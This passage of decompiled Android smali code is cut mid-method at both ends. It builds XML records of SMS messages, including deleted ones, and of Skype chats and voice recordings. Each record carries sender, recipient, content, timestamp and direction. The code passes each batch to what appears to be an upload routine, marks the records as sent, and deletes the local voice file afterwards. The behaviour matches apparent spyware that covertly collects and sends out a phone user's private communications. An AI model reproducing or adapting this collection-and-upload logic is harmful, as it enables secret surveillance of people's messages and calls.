    .line 107
    invoke-static {v3}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 108
    .line 109
    .line 110
    move-result-object v3

    .line 111
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 112
    .line 113
    .line 114
    const-string v3, "</Recipient><TimeStamp>"

    .line 115
    .line 116
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 117
    .line 118
    .line 119
    iget-object v3, v13, Lj1/u;->d:Ljava/lang/String;

    .line 120
    .line 121
    invoke-virtual {v3, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 122
    .line 123
    .line 124
    move-result v3

    .line 125
    if-eqz v3, :cond_3

    .line 126
    .line 127
    goto :goto_1

    .line 128
    :cond_3
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 129
    .line 130
    .line 131
    iget-object v3, v13, Lj1/u;->d:Ljava/lang/String;

    .line 132
    .line 133
    invoke-static {v3}, Ljava/lang/Long;->valueOf(Ljava/lang/String;)Ljava/lang/Long;

    .line 134
    .line 135
    .line 136
    move-result-object v3

    .line 137
    invoke-virtual {v3}, Ljava/lang/Long;->longValue()J

    .line 138
    .line 139
    .line 140
    move-result-wide v3

    .line 141
    long-to-double v3, v3

    .line 142
    const-wide v5, 0x3f50624dd2f1a9fcL    # 0.001

    .line 143
    .line 144
    .line 145
    .line 146
    .line 147
    mul-double v3, v3, v5

    .line 148
    .line 149
    double-to-long v3, v3

    .line 150
    invoke-virtual {v2, v3, v4}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 151
    .line 152
    .line 153
    :goto_1
    const-string v3, "</TimeStamp><Deleted>"

    .line 154
    .line 155
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 156
    .line 157
    .line 158
    iget-object v3, v13, Lj1/u;->m:Ljava/lang/String;

    .line 159
    .line 160
    invoke-virtual {v3, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 161
    .line 162
    .line 163
    move-result v3

    .line 164
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 165
    .line 166
    .line 167
    const-string v3, "</Deleted><Flag>"

    .line 168
    .line 169
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 170
    .line 171
    .line 172
    iget-object v3, v13, Lj1/u;->a:Ljava/lang/String;

    .line 173
    .line 174
    const-string v4, "Incoming"

    .line 175
    .line 176
    invoke-virtual {v3, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 177
    .line 178
    .line 179
    move-result v3

    .line 180
    xor-int/lit8 v3, v3, 0x1

    .line 181
    .line 182
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 183
    .line 184
    .line 185
    const-string v3, "</Flag><AppName>11</AppName><log_type>1</log_type></Conversation>"

    .line 186
    .line 187
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 188
    .line 189
    .line 190
    invoke-static {v2}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 191
    .line 192
    .line 193
    move-result-object v5

    .line 194
    sget-object v6, Ll/e;->o:Ljava/lang/String;

    .line 195
    .line 196
    const-string v7, "SMS_del\n"

    .line 197
    .line 198
    move-object/from16 v2, p3

    .line 199
    .line 200
    move-object v3, p0

    .line 201
    move-object/from16 v4, p2

    .line 202
    .line 203
    invoke-static/range {v2 .. v7}, Lw/f;->W(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 204
    .line 205
    .line 206
    move-result v2

    .line 207
    sput-boolean v2, Lw/f;->g:Z

    .line 208
    .line 209
    sget-boolean v2, Lw/f;->g:Z

    .line 210
    .line 211
    if-eqz v2, :cond_4

    .line 212
    .line 213
    const-string v6, "dateTime"

    .line 214
    .line 215
    iget-object v7, v13, Lj1/u;->d:Ljava/lang/String;

    .line 216
    .line 217
    const-string v3, "message"

    .line 218
    .line 219
    const-string v4, "RecType"

    .line 220
    .line 221
    const-string v5, "5"

    .line 222
    .line 223
    move-object v2, v0

    .line 224
    invoke-virtual/range {v2 .. v7}, Ln1/c;->R(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 225
    .line 226
    .line 227
    goto :goto_2

    .line 228
    :cond_4
    sput-boolean v11, Lw/f;->g:Z

    .line 229
    .line 230
    :goto_2
    add-int/lit8 v12, v12, 0x1

    .line 231
    .line 232
    goto/16 :goto_0

    .line 233
    .line 234
    :cond_5
    :goto_3
    return-object v1
.end method

.method public static declared-synchronized r(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 19

    .line 1
    move-object/from16 v7, p3

    .line 2
    .line 3
    const-class v8, Lw/f;

    .line 4
    .line 5
    monitor-enter v8

    .line 6
    :try_start_0
    invoke-static/range {p3 .. p3}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 7
    .line 8
    .line 9
    move-result v0

    .line 10
    if-nez v0, :cond_0

    .line 11
    .line 12
    const-string v0, ""
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    .line 13
    .line 14
    monitor-exit v8

    .line 15
    return-object v0

    .line 16
    :catchall_0
    move-exception v0

    .line 17
    goto/16 :goto_9

    .line 18
    .line 19
    :cond_0
    :try_start_1
    new-instance v9, Ln1/c;

    .line 20
    .line 21
    invoke-direct {v9, v7}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 22
    .line 23
    .line 24
    const-string v0, ""

    .line 25
    .line 26
    invoke-static/range {p3 .. p3}, Ln1/f;->z0(Landroid/content/Context;)Z

    .line 27
    .line 28
    .line 29
    invoke-static {}, Ln1/f;->w0()Ljava/lang/String;

    .line 30
    .line 31
    .line 32
    move-result-object v1

    .line 33
    const-string v2, "skypelogs"

    .line 34
    .line 35
    const-string v3, ""

    .line 36
    .line 37
    invoke-virtual {v9, v2, v1, v3}, Ln1/c;->E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 38
    .line 39
    .line 40
    move-result-object v10

    .line 41
    invoke-virtual {v10}, Ljava/util/Vector;->size()I

    .line 42
    .line 43
    .line 44
    move-result v11

    .line 45
    if-nez v11, :cond_1

    .line 46
    .line 47
    const-string v0, ""
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 48
    .line 49
    monitor-exit v8

    .line 50
    return-object v0

    .line 51
    :cond_1
    :try_start_2
    const-string v2, ""

    .line 52
    .line 53
    const/4 v12, 0x0

    .line 54
    move-object v3, v0

    .line 55
    move-object v0, v1

    .line 56
    move-object v13, v2

    .line 57
    const/4 v14, 0x0

    .line 58
    :goto_0
    invoke-virtual {v10}, Ljava/util/Vector;->size()I

    .line 59
    .line 60
    .line 61
    move-result v1

    .line 62
    if-ge v14, v1, :cond_11

    .line 63
    .line 64
    invoke-virtual {v10, v14}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 65
    .line 66
    .line 67
    move-result-object v1

    .line 68
    move-object v15, v1

    .line 69
    check-cast v15, Lj1/u;

    .line 70
    .line 71
    iget-object v1, v15, Lj1/u;->m:Ljava/lang/String;

    .line 72
    .line 73
    const-string v2, "-1"

    .line 74
    .line 75
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 76
    .line 77
    .line 78
    move-result v1

    .line 79
    if-eqz v1, :cond_2

    .line 80
    .line 81
    goto/16 :goto_8

    .line 82
    .line 83
    :cond_2
    iget-object v1, v15, Lj1/u;->m:Ljava/lang/String;

    .line 84
    .line 85
    const-string v2, "1"

    .line 86
    .line 87
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 88
    .line 89
    .line 90
    move-result v1

    .line 91
    if-nez v1, :cond_4

    .line 92
    .line 93
    invoke-virtual {v3}, Ljava/lang/String;->length()I

    .line 94
    .line 95
    .line 96
    move-result v1

    .line 97
    if-lez v1, :cond_4

    .line 98
    .line 99
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 100
    .line 101
    new-instance v1, Ljava/lang/StringBuilder;

    .line 102
    .line 103
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 104
    .line 105
    .line 106
    const-string v2, " Skype "

    .line 107
    .line 108
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 109
    .line 110
    .line 111
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 112
    .line 113
    .line 114
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 115
    .line 116
    .line 117
    move-result-object v5

    .line 118
    const-string v6, "1"

    .line 119
    .line 120
    move-object/from16 v1, p3

    .line 121
    .line 122
    move-object/from16 v2, p2

    .line 123
    .line 124
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 125
    .line 126
    .line 127
    move-result v1

    .line 128
    sput-boolean v1, Lw/f;->g:Z

    .line 129
    .line 130
    const-string v3, ""

    .line 131
    .line 132
    sget-boolean v1, Lw/f;->g:Z

    .line 133
    .line 134
    if-eqz v1, :cond_3

    .line 135
    .line 136
    goto :goto_1

    .line 137
    :cond_3
    sput-boolean v12, Lw/f;->g:Z

    .line 138
    .line 139
    const-string v0, ""
    :try_end_2
    .catchall {:try_start_2 .. :try_end_2} :catchall_0

    .line 140
    .line 141
    monitor-exit v8

    .line 142
    return-object v0

    .line 143
    :cond_4
    :goto_1
    :try_start_3
    new-instance v1, Ljava/lang/StringBuilder;

    .line 144
    .line 145
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 146
    .line 147
    .line 148
    const-string v2, "<Conversation><GroupChat>"

    .line 149
    .line 150
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 151
    .line 152
    .line 153
    iget-object v2, v15, Lj1/u;->n:Ljava/lang/String;

    .line 154
    .line 155
    invoke-static {v2}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 156
    .line 157
    .line 158
    move-result-object v2

    .line 159
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 160
    .line 161
    .line 162
    const-string v2, "</GroupChat><Sender>"

    .line 163
    .line 164
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 165
    .line 166
    .line 167
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 168
    .line 169
    .line 170
    move-result-object v1

    .line 171
    new-instance v2, Ljava/lang/StringBuilder;

    .line 172
    .line 173
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 174
    .line 175
    .line 176
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 177
    .line 178
    .line 179
    iget-object v1, v15, Lj1/u;->b:Ljava/lang/String;

    .line 180
    .line 181
    invoke-static {v1}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 182
    .line 183
    .line 184
    move-result-object v1

    .line 185
    invoke-static {v1}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 186
    .line 187
    .line 188
    move-result-object v1

    .line 189
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 190
    .line 191
    .line 192
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 193
    .line 194
    .line 195
    move-result-object v1

    .line 196
    new-instance v2, Ljava/lang/StringBuilder;

    .line 197
    .line 198
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 199
    .line 200
    .line 201
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 202
    .line 203
    .line 204
    const-string v1, "</Sender><Recipient>"

    .line 205
    .line 206
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 207
    .line 208
    .line 209
    iget-object v1, v15, Lj1/u;->k:Ljava/lang/String;

    .line 210
    .line 211
    invoke-static {v1}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 212
    .line 213
    .line 214
    move-result-object v1

    .line 215
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 216
    .line 217
    .line 218
    const-string v1, "</Recipient><Content>"

    .line 219
    .line 220
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 221
    .line 222
    .line 223
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 224
    .line 225
    .line 226
    move-result-object v1

    .line 227
    iget-object v2, v15, Lj1/u;->m:Ljava/lang/String;

    .line 228
    .line 229
    const-string v4, "1"

    .line 230
    .line 231
    invoke-virtual {v2, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 232
    .line 233
    .line 234
    move-result v2

    .line 235
    if-nez v2, :cond_6

    .line 236
    .line 237
    iget-object v13, v15, Lj1/u;->c:Ljava/lang/String;

    .line 238
    .line 239
    invoke-static {v7, v13}, Lw/f;->V(Landroid/content/Context;Ljava/lang/String;)Ljava/lang/String;

    .line 240
    .line 241
    .line 242
    move-result-object v2

    .line 243
    if-nez v2, :cond_5

    .line 244
    .line 245
    goto/16 :goto_8

    .line 246
    .line 247
    :cond_5
    new-instance v4, Ljava/lang/StringBuilder;

    .line 248
    .line 249
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 250
    .line 251
    .line 252
    invoke-virtual {v4, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 253
    .line 254
    .line 255
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 256
    .line 257
    .line 258
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 259
    .line 260
    .line 261
    move-result-object v1

    .line 262
    goto :goto_2

    .line 263
    :cond_6
    new-instance v2, Ljava/lang/StringBuilder;

    .line 264
    .line 265
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 266
    .line 267
    .line 268
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 269
    .line 270
    .line 271
    iget-object v1, v15, Lj1/u;->c:Ljava/lang/String;

    .line 272
    .line 273
    invoke-static {v1}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 274
    .line 275
    .line 276
    move-result-object v1

    .line 277
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 278
    .line 279
    .line 280
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 281
    .line 282
    .line 283
    move-result-object v1

    .line 284
    :goto_2
    new-instance v2, Ljava/lang/StringBuilder;

    .line 285
    .line 286
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 287
    .line 288
    .line 289
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 290
    .line 291
    .line 292
    const-string v1, "</Content><TimeStamp>"

    .line 293
    .line 294
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 295
    .line 296
    .line 297
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 298
    .line 299
    .line 300
    move-result-object v1

    .line 301
    iget-object v2, v15, Lj1/u;->d:Ljava/lang/String;

    .line 302
    .line 303
    const-string v4, ""

    .line 304
    .line 305
    invoke-virtual {v2, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 306
    .line 307
    .line 308
    move-result v2

    .line 309
    if-eqz v2, :cond_7

    .line 310
    .line 311
    :goto_3
    move-object v6, v0

    .line 312
    goto :goto_4

    .line 313
    :cond_7
    iget-object v0, v15, Lj1/u;->d:Ljava/lang/String;

    .line 314
    .line 315
    new-instance v2, Ljava/lang/StringBuilder;

    .line 316
    .line 317
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 318
    .line 319
    .line 320
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 321
    .line 322
    .line 323
    const-string v1, ""

    .line 324
    .line 325
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 326
    .line 327
    .line 328
    iget-object v1, v15, Lj1/u;->d:Ljava/lang/String;

    .line 329
    .line 330
    invoke-static {v1}, Ljava/lang/Long;->valueOf(Ljava/lang/String;)Ljava/lang/Long;

    .line 331
    .line 332
    .line 333
    move-result-object v1

    .line 334
    invoke-virtual {v1}, Ljava/lang/Long;->longValue()J

    .line 335
    .line 336
    .line 337
    move-result-wide v4

    .line 338
    long-to-double v4, v4

    .line 339
    const-wide v16, 0x3f50624dd2f1a9fcL    # 0.001

    .line 340
    .line 341
    .line 342
    .line 343
    .line 344
    mul-double v4, v4, v16

    .line 345
    .line 346
    double-to-long v4, v4

    .line 347
    invoke-virtual {v2, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 348
    .line 349
    .line 350
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 351
    .line 352
    .line 353
    move-result-object v1

    .line 354
    goto :goto_3

    .line 355
    :goto_4
    new-instance v0, Ljava/lang/StringBuilder;

    .line 356
    .line 357
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 358
    .line 359
    .line 360
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 361
    .line 362
    .line 363
    const-string v1, "</TimeStamp><Flag>"

    .line 364
    .line 365
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 366
    .line 367
    .line 368
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 369
    .line 370
    .line 371
    move-result-object v0

    .line 372
    new-instance v1, Ljava/lang/StringBuilder;

    .line 373
    .line 374
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 375
    .line 376
    .line 377
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 378
    .line 379
    .line 380
    iget-object v0, v15, Lj1/u;->a:Ljava/lang/String;

    .line 381
    .line 382
    const-string v2, "Incoming"

    .line 383
    .line 384
    invoke-virtual {v0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 385
    .line 386
    .line 387
    move-result v0

    .line 388
    xor-int/lit8 v0, v0, 0x1

    .line 389
    .line 390
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 391
    .line 392
    .line 393
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 394
    .line 395
    .line 396
    move-result-object v0

    .line 397
    new-instance v1, Ljava/lang/StringBuilder;

    .line 398
    .line 399
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 400
    .line 401
    .line 402
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 403
    .line 404
    .line 405
    const-string v0, "</Flag><AppName>3</AppName></Conversation>"

    .line 406
    .line 407
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 408
    .line 409
    .line 410
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 411
    .line 412
    .line 413
    move-result-object v0

    .line 414
    new-instance v1, Ljava/lang/StringBuilder;

    .line 415
    .line 416
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 417
    .line 418
    .line 419
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 420
    .line 421
    .line 422
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 423
    .line 424
    .line 425
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 426
    .line 427
    .line 428
    move-result-object v3

    .line 429
    iget-object v0, v15, Lj1/u;->m:Ljava/lang/String;

    .line 430
    .line 431
    const-string v1, "1"

    .line 432
    .line 433
    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 434
    .line 435
    .line 436
    move-result v0

    .line 437
    if-nez v0, :cond_9

    .line 438
    .line 439
    invoke-virtual {v3}, Ljava/lang/String;->length()I

    .line 440
    .line 441
    .line 442
    move-result v0

    .line 443
    if-lez v0, :cond_9

    .line 444
    .line 445
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 446
    .line 447
    new-instance v0, Ljava/lang/StringBuilder;

    .line 448
    .line 449
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 450
    .line 451
    .line 452
    const-string v1, " Skype "

    .line 453
    .line 454
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 455
    .line 456
    .line 457
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 458
    .line 459
    .line 460
    const-string v1, "voice\n"

    .line 461
    .line 462
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 463
    .line 464
    .line 465
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 466
    .line 467
    .line 468
    move-result-object v5

    .line 469
    iget-object v0, v15, Lj1/u;->m:Ljava/lang/String;

    .line 470
    .line 471
    move-object/from16 v1, p3

    .line 472
    .line 473
    move-object/from16 v2, p2

    .line 474
    .line 475
    move-object/from16 v18, v6

    .line 476
    .line 477
    move-object v6, v0

    .line 478
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 479
    .line 480
    .line 481
    move-result v0

    .line 482
    sput-boolean v0, Lw/f;->g:Z

    .line 483
    .line 484
    const-string v16, ""

    .line 485
    .line 486
    sget-boolean v0, Lw/f;->g:Z

    .line 487
    .line 488
    if-eqz v0, :cond_8

    .line 489
    .line 490
    const-string v2, "skypelogs"

    .line 491
    .line 492
    const-string v3, "RecType"

    .line 493
    .line 494
    sget-object v4, Lw/f;->f:Ljava/lang/String;

    .line 495
    .line 496
    const-string v5, "content"

    .line 497
    .line 498
    move-object v1, v9

    .line 499
    move-object v6, v13

    .line 500
    invoke-virtual/range {v1 .. v6}, Ln1/c;->R(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_0

    .line 501
    .line 502
    .line 503
    :try_start_4
    new-instance v0, Ljava/io/File;

    .line 504
    .line 505
    iget-object v1, v15, Lj1/u;->c:Ljava/lang/String;

    .line 506
    .line 507
    invoke-direct {v0, v1}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 508
    .line 509
    .line 510
    invoke-virtual {v0}, Ljava/io/File;->delete()Z
    :try_end_4
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_4} :catch_0
    .catchall {:try_start_4 .. :try_end_4} :catchall_0

    .line 511
    .line 512
    .line 513
    goto :goto_5

    .line 514
    :catch_0
    move-exception v0

    .line 515
    :try_start_5
    invoke-virtual {v0}, Ljava/lang/Throwable;->printStackTrace()V

    .line 516
    .line 517
    .line 518
    :goto_5
    move-object/from16 v3, v16

    .line 519
    .line 520
    goto :goto_6

    .line 521
    :cond_8
    sput-boolean v12, Lw/f;->g:Z

    .line 522
    .line 523
    const-string v0, ""
    :try_end_5
    .catchall {:try_start_5 .. :try_end_5} :catchall_0

    .line 524
    .line 525
    monitor-exit v8

    .line 526
    return-object v0

    .line 527
    :cond_9
    move-object/from16 v18, v6

    .line 528
    .line 529
    :goto_6
    :try_start_6
    iget-object v0, v15, Lj1/u;->m:Ljava/lang/String;

    .line 530
    .line 531
    const-string v1, "1"

    .line 532
    .line 533
    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 534
    .line 535
    .line 536
    move-result v0

    .line 537
    if-eqz v0, :cond_10

    .line 538
    .line 539
    if-nez v14, :cond_c

    .line 540
    .line 541
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 542
    .line 543
    new-instance v0, Ljava/lang/StringBuilder;

    .line 544
    .line 545
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 546
    .line 547
    .line 548
    const-string v1, " Skype "

    .line 549
    .line 550
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 551
    .line 552
    .line 553
    move-object/from16 v15, v18

    .line 554
    .line 555
    invoke-virtual {v0, v15}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 556
    .line 557
    .line 558
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 559
    .line 560
    .line 561
    move-result-object v5

    .line 562
    const-string v6, "1"

    .line 563
    .line 564
    move-object/from16 v1, p3

    .line 565
    .line 566
    move-object/from16 v2, p2

    .line 567
    .line 568
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 569
    .line 570
    .line 571
    move-result v0

    .line 572
    sput-boolean v0, Lw/f;->g:Z

    .line 573
    .line 574
    const-string v3, ""

    .line 575
    .line 576
    sget-boolean v0, Lw/f;->g:Z

    .line 577
    .line 578
    if-eqz v0, :cond_b

    .line 579
    .line 580
    :cond_a
    :goto_7
    move-object v0, v15

    .line 581
    goto :goto_8

    .line 582
    :cond_b
    sput-boolean v12, Lw/f;->g:Z

    .line 583
    .line 584
    const-string v0, ""
    :try_end_6
    .catchall {:try_start_6 .. :try_end_6} :catchall_0

    .line 585
    .line 586
    monitor-exit v8

    .line 587
    return-object v0

    .line 588
    :cond_c
    move-object/from16 v15, v18

    .line 589
    .line 590
    :try_start_7
    sget-boolean v0, Lw/f;->g:Z

    .line 591
    .line 592
    if-eqz v0, :cond_a

    .line 593
    .line 594
    rem-int/lit8 v0, v14, 0x64

    .line 595
    .line 596
    if-nez v0, :cond_d

    .line 597
    .line 598
    if-lt v14, v11, :cond_e

    .line 599
    .line 600
    :cond_d
    add-int/lit8 v0, v11, -0x1

    .line 601
    .line 602
    if-ne v14, v0, :cond_a

    .line 603
    .line 604
    :cond_e
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 605
    .line 606
    new-instance v0, Ljava/lang/StringBuilder;

    .line 607
    .line 608
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 609
    .line 610
    .line 611
    const-string v1, " Skype "

    .line 612
    .line 613
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 614
    .line 615
    .line 616
    invoke-virtual {v0, v15}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 617
    .line 618
    .line 619
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 620
    .line 621
    .line 622
    move-result-object v5

    .line 623
    const-string v6, "1"

    .line 624
    .line 625
    move-object/from16 v1, p3

    .line 626
    .line 627
    move-object/from16 v2, p2

    .line 628
    .line 629
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 630
    .line 631
    .line 632
    move-result v0

    .line 633
    sput-boolean v0, Lw/f;->g:Z

    .line 634
    .line 635
    const-string v3, ""

